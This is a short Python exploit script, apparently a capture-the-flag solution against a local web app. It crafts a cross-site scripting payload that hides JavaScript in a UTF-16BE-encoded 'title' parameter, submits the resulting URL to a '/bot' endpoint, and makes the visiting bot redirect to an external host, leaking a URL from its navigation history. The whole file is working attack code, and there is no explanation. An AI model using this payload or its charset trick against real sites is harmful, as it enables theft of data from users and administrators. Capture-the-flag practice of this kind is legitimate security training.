#!/usr/bin/env python3
from requests.models import PreparedRequest
import requests

HOST = "http://localhost:3000"
EXFIL = "https://v9dqjvde.rr.jtw.sh"


def encode_params(params):
    req = PreparedRequest()
    req.prepare_url(HOST + "/page", params)
    return req.url


js = f"(location=`{EXFIL}?${{navigation.entries()[1].url}}`)"
script_src = encode_params({
    "title": b"a" + f"={js}//".encode("utf-16be"),
    "html": "html"
})
html = f'<style></style/><script src="{script_src}" charset="utf-16be"></script></style>'

url = encode_params({
    "html": html,
    "title": "title"
})
print(url)

r = requests.post(HOST + "/bot", data={"url": url})
print(r.text)
